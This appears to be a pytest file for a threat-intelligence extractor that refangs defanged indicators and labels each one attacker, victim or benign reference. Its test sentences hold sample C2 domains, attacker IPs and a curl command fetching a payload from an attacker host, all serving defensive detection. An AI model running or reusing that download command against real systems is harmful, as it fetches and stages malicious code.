"""Track A3: defanged IOCs are found (IOCFinder already refangs them) and every IOC gets a role."""
import pytest

from ioc_hunter.extraction.pipeline import find_sentence_iocs
from ioc_hunter.extraction.roles import assign_roles, near, publisher_domain, role_of
from ioc_hunter.models import IOC


@pytest.mark.parametrize("sentence, expected", [
    ("The C2 is hxxp://evil[.]com/a.php", ("url", "http://evil.com/a.php")),
    ("It beacons to evil(.)com every hour.", ("domain", "evil.com")),
    ("It beacons to evil[dot]com every hour.", ("domain", "evil.com")),
    ("It beacons to evil{.}com every hour.", ("domain", "evil.com")),
    ("Traffic went to 45.77.12[.]9 on port 443.", ("ipv4", "45.77.12.9")),
    ("Traffic went to 45[.]77[.]12[.]9 on port 443.", ("ipv4", "45.77.12.9")),
    ("Payload at hxxps[:]//evil[.]com/x", ("url", "https://evil.com/x")),
    ("Payload at hXXp://evil[.]com/x", ("url", "http://evil.com/x")),
])
def test_defanged_values_are_found(sentence, expected):
    assert expected in find_sentence_iocs([sentence])[0]


def test_defanged_email_is_found():
    assert ("email", "user@evil.com") in find_sentence_iocs(["Mail came from user[at]evil[.]com."], extended=True)[0]


def test_deny_list_and_publisher():
    assert role_of("domain", "securelist.com", ["Read more on securelist.com"]).role == "benign-reference"
    assert role_of("url", "https://www.bleepingcomputer.com/news/x/", [""]).role == "benign-reference"
    r = role_of("domain", "acme-research.com", ["The C2 list is on acme-research.com"], publisher="acme-research.com")
    assert r.role == "benign-reference" and r.reason == "publisher's own site"
    assert publisher_domain("https://www.welivesecurity.com/2020/05/26/x/") == "welivesecurity.com"


def test_platform_bare_host_is_reference_but_abused_paths_are_not():
    assert role_of("domain", "github.com", ["Code is on github.com"]).role == "benign-reference"
    r = role_of("url", "https://pastebin.com/raw/Ab12Cd", ["The loader downloads the next stage from "
                                                         "hxxps://pastebin[.]com/raw/Ab12Cd"])
    assert r.role == "attacker"
    assert role_of("domain", "evil.blob.core.windows.net", ["Payloads were hosted on evil.blob.core.windows.net"]
                   ).role == "attacker"
    assert role_of("email", "badguy@gmail.com", ["Phishing email sent from badguy@gmail.com"]).role == "attacker"


def test_cues_attacker_victim_reference_in_that_order():
    assert role_of("domain", "update-check.net", ["The implant beacons to update-check.net."]).role == "attacker"
    assert role_of("domain", "ministry.gov.xx", ["The group targeted ministry.gov.xx in March."]).role == "victim"
    assert role_of("domain", "acme.org", ["According to acme.org the campaign is ongoing."]).role == \
        "benign-reference"
    both = role_of("domain", "evil.net", ["Victims received emails with links to the C2 evil.net."])
    assert both.role == "attacker"


def test_cue_comes_from_near_the_ioc_not_the_whole_sentence():
    s = ("The group targeted bank-portal.example.xx, a site used by customers of the bank, in a long campaign "
         "that went on for many months across several countries; much later the analysts found that the "
         "malware C2 was update-check.net.")
    assert role_of("domain", "bank-portal.example.xx", [s]).role == "victim"
    assert role_of("domain", "update-check.net", [s]).role == "attacker"
    assert "evil[.]com" in near("evil.com", "The C2 evil[.]com was used.")


def test_lists_hashes_private_ips_and_unclear():
    assert role_of("domain", "kjh23.top", ["kjh23[.]top"]).role == "attacker"
    assert role_of("sha256", "a" * 64, ["Sample:"]).role == "attacker"
    assert role_of("ipv4", "192.168.1.10", ["The C2 was 192.168.1.10"]).role == "unclear"
    assert role_of("domain", "something.org", ["They mentioned something.org."]).role == "unclear"


def test_assign_roles_keeps_every_ioc():
    iocs = [IOC("evil.com", "domain", ["C2 at evil.com"]), IOC("kaspersky.com", "domain", ["see kaspersky.com"])]
    roles = assign_roles(iocs)
    assert [r.role for r in roles] == ["attacker", "benign-reference"] and len(roles) == len(iocs)


def test_platform_hosts_skip_the_deny_list_and_rows_of_indicators_are_attacker():
    r = role_of("url", "https://drive.google.com/uc?export=download&id=1xw", ["hxxps://drive.google[.]com/uc?export="
                                                                            "download&id=1xw"])
    assert r.role == "attacker"
    row = "hanagram[.]jp thefinetreats[.]com caduff-sa[.]ch jeepcarlease[.]com carleasingguru[.]com"
    assert role_of("domain", "carleasingguru.com", [row]).role == "attacker"
    assert role_of("ipv4", "146.70.106.89", ["Operators were observed sending threatening emails from "
                                             "146.70.106[.]89, an IP address linked to the victim's rival."]
                   ).role == "attacker"
    assert role_of("url", "https://media.defense.gov/2024/x.PDF",
                   ["2024. https://media.defense.gov/2024/x.PDF [ 3 ] NSA et al."]).role == "benign-reference"


def test_command_lines_and_look_alikes_are_attacker():
    assert role_of("url", "http://utizviewstation.com/msuitl.tar",
                   ["curl -o C:\ProgramData\msuitl.tar hxxp://utizviewstation[.]com/msuitl.tar"]).role == "attacker"
    assert role_of("domain", "rannd.org", ["Servers were reached through domain names similar to legitimate "
                                           "websites, such as rannd[.]org instead of rand.org."]).role == "attacker"
    assert role_of("ipv4", "92.222.136.105", ["Within a few days the domain was resolving to 92.222.136[.]105."]
                   ).role == "attacker"
